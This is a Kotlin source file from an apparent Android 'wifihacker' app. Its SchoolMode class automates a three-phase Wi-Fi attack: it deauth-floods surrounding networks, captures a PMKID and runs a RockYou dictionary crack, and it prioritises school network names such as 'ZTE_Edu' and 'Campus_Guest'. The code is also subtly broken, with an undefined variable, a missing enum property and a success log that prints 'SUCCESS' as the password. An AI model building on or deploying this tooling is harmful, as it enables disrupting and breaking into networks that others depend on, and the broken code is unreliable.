package com.zte.wifihacker

import android.util.Log
import android.widget.Toast
import java.text.SimpleDateFormat
import java.util.*

/**
 * SchoolMode - Unified controller for the combined attack mode
 * Executes 3 phases automatically: Deauth → PMKID Discovery → Dictionary Attack
 */
class SchoolMode {

    companion object {
        const val TAG = "SchoolMode"
        
        // Default timeouts in seconds
        const val DEFAULT_DEAUTH_TIMEOUT = 10L
        const val DEFAULT_PMKID_TIMEOUT = 20L
        const val DEFAULT_CRACK_TIMEOUT = 60L
        
        // School networks to prioritize
        private val SCHOOL_NETWORKS = listOf(
            "ZTE_Edu",
            "School_Free",
            "Education_WiFi",
            "Campus_Guest",
            "ZTE_Education",
            "School_Net"
        )
    }

    private var isRunning: Boolean = false
    private var currentPhase: Int = 0 // 0=none, 1=deauth, 2=pmkid, 3=crack
    
    private var deauthAttacker: DeauthAttacker? = null
    private var pmkidScanner: PmkidScanner? = null
    private var dictionaryAttacker: DictionaryAttacker? = null

    // Configuration
    private var deauthTimeout: Long = DEFAULT_DEAUTH_TIMEOUT
    private var pmkidTimeout: Long = DEFAULT_PMKID_TIMEOUT
    private var crackTimeout: Long = DEFAULT_CRACK_TIMEOUT
    private var dictionary: DictionaryAttacker.DictionaryType = DictionaryAttacker.DictionaryType.ROCKYOU
    private var autoStartAfterScan: Boolean = true
    private var manualControl: Boolean = false

    // Statistics
    private var packetsSent: Int = 0
    private var networksFound: Int = 0
    private var startTime: Long = 0

    // Callbacks
    var onPhaseChange: ((Int, String) -> Unit)? = null
    var onProgressUpdate: ((Int, Int, String) -> Unit)? = null
    var onLog: ((String) -> Unit)? = null
    var onResult: ((String, String) -> Unit)? = null

    // Current target network
    private var targetNetwork: NetworkInfo? = null

    class NetworkInfo {
        var ssid: String = ""
        var bssid: String = ""
        var channel: Int = 0
        var signal: Int = 0
        var pmkid: String? = null
    }

    enum class Phase {
        DEAUTH,
        PMKID,
        DICTIONARY,
        COMPLETE
    }

    fun initialize() {
        deauthAttacker = DeauthAttacker()
        pmkidScanner = PmkidScanner()
        dictionaryAttacker = DictionaryAttacker()
        isRunning = false
        currentPhase = 0
        packetsSent = 0
        networksFound = 0
        startTime = System.currentTimeMillis()
        Log.d(TAG, "SchoolMode initialized")
    }

    fun setConfiguration(
        deauthTimeout: Long = DEFAULT_DEAUTH_TIMEOUT,
        pmkidTimeout: Long = DEFAULT_PMKID_TIMEOUT,
        crackTimeout: Long = DEFAULT_CRACK_TIMEOUT,
        dictionaryType: DictionaryAttacker.DictionaryType = DictionaryAttacker.DictionaryType.ROCKYOU,
        autoStart: Boolean = true,
        manualControl: Boolean = false
    ) {
        this.deauthTimeout = deauthTimeout
        this.pmkidTimeout = pmkidTimeout
        this.crackTimeout = crackTimeout
        this.dictionary = dictionaryType
        this.autoStartAfterScan = autoStart
        this.manualControl = manualControl
        Log.d(TAG, "Configuration set: deauth=$deauthTimeouts, pmkid=$pmkidTimeout, crack=$crackTimeout")
    }

    fun start(targetNetwork: NetworkInfo? = null) {
        if (isRunning) {
            stop()
        }
        
        initialize()
        this.targetNetwork = targetNetwork
        
        isRunning = true
        currentPhase = 0
        packetsSent = 0
        networksFound = 0
        startTime = System.currentTimeMillis()
        
        Log.d(TAG, "SchoolMode started - Phase 1: Deauth attack")
        transitionToPhase(Phase.DEAUTH)
    }

    private fun transitionToPhase(phase: Phase) {
        currentPhase = phase.value
        isRunning = phase != Phase.COMPLETE
        
        when (phase) {
            Phase.DEAUTH -> {
                Log.d(TAG, "Transitioning to Phase 1: Deauth attack")
                startDeauthAttack()
            }
            Phase.PMKID -> {
                Log.d(TAG, "Transitioning to Phase 2: PMKID discovery")
                startPmkidDiscovery()
            }
            Phase.DICTIONARY -> {
                Log.d(TAG, "Transitioning to Phase 3: Dictionary attack")
                startDictionaryAttack()
            }
            Phase.COMPLETE -> {
                Log.d(TAG, "SchoolMode completed")
                updateStatistics()
            }
        }
        
        onPhaseChange?.invoke(currentPhase, phase.name)
    }

    private fun startDeauthAttack() {
        if (targetNetwork == null) {
            Log.w(TAG, "No target network specified for deauth")
            // Start deauth for all networks
            Log.d(TAG, "Sending deauth packets to surrounding networks")
        } else {
            Log.d(TAG, "Deauth attack on: ${targetNetwork?.ssid}")
        }
        
        deauthAttacker?.start(
            targetNetwork?.bssid ?: "",
            interval = 1000L
        ) { packets ->
            packetsSent += packets
            updateProgress(Phase.DEAUTH, minOf((packetsSent / 10) * 10, 100))
            onLog?.invoke("Фаза 1/3: Deauth - отправлено $packets packets")
        }
    }

    private fun startPmkidDiscovery() {
        targetNetwork?.let { network ->
            pmkidScanner?.scanBeacons { pmkid ->
                if (pmkid != null) {
                    targetNetwork.pmkid = pmkid
                    Log.d(TAG, "PMKID found for ${network.ssid}: $pmkid")
                    updateProgress(Phase.PMKID, 100)
                    onLog?.invoke("Фаза 2/3: PMKID found для ${network.ssid}")
                    onResult?.invoke(network.ssid, pmkid)
                    
                    // Transition to dictionary attack after delay
                    if (isRunning) {
                        schedulePhaseTransition(Phase.DICTIONARY, delay = 2000)
                    }
                } else {
                    Log.w(TAG, "No PMKID found for ${network.ssid}")
                    onLog?.invoke("Фаза 2/3: PMKID not found for ${network.ssid}")
                    
                    // If no PMKID, still try dictionary attack with beacon PMKID
                    schedulePhaseTransition(Phase.DICTIONARY, delay = 3000)
                }
            }
        }
    }

    private fun startDictionaryAttack() {
        targetNetwork?.let { network ->
            dictionaryAttacker?.loadDictionary(dictionary)
            
            dictionaryAttacker?.startAttack(network.ssid, network.pmkid ?: "") { result ->
                val timestamp = SimpleDateFormat("HH:mm:ss", Locale.getDefault()).format(Date())
                if (result == "SUCCESS") {
                    onLog?.invoke("✅ $timestamp SUCCESS! Password: '$result'")
                    updateProgress(Phase.DICTIONARY, 100)
                } else {
                    onLog?.invoke("❌ $timestamp Testing '$result'... (no handshake)")
                }
            }
            
            Log.d(TAG, "Starting dictionary attack on ${targetNetwork?.ssid}")
        }
    }

    private fun schedulePhaseTransition(phase: Phase, delay: Long = 5000L) {
        val handler = android.os.Handler(android.os.Looper.getMainLooper())
        handler.postDelayed({
            if (isRunning) {
                transitionToPhase(phase)
            }
        }, delay)
    }

    private fun updateProgress(phase: Phase, progress: Int) {
        val phaseNames = mapOf(
            0 to "Deauth",
            1 to "PMKID",
            2 to "Dictionary"
        )
        val phaseName = phaseNames[phase.value] ?: "Unknown"
        onProgressUpdate?.invoke(phase.value, progress, phaseName)
    }

    private fun updateStatistics() {
        val duration = (System.currentTimeMillis() - startTime) / 1000
        onLog?.invoke("📊 Statistics: Packets=$packetsSent, Networks=$networksFound, Time=${duration}s")
    }

    fun stop() {
        if (!isRunning) return
        
        Log.d(TAG, "SchoolMode stopping - Phase: $currentPhase")
        isRunning = false
        
        deauthAttacker?.stop()
        dictionaryAttacker?.stop()
        
        // Update log with statistics
        val duration = (System.currentTimeMillis() - startTime) / 1000
        onLog?.invoke("⏹ Stopped after ${duration}s at Phase $currentPhase ($currentPhase) - Packets: $packetsSent")
    }

    fun getCurrentPhase(): Phase {
        return Phase.values()[currentPhase]
    }

    fun getPhaseStatus(): String {
        val phaseNames = mapOf(
            0 to "Ожидание",
            1 to "Деаут атака",
            2 to "PMKID обнаружение",
            3 to "Dictionary attack"
        )
        return phaseNames[currentPhase] ?: "Unknown"
    }

    fun getProgress(phase: Phase): Int {
        return when (phase) {
            Phase.DEAUTH -> packetsSent / 10
            Phase.PMKID -> if (targetNetwork?.pmkid != null) 100 else 0
            Phase.DICTIONARY -> 50 // Simplified
        }
    }

    fun hasPmkid(network: String?): Boolean {
        return targetNetwork?.ssid == network && targetNetwork?.pmkid != null
    }

    fun reset() {
        stop()
        currentPhase = 0
        packetsSent = 0
        networksFound = 0
    }
}
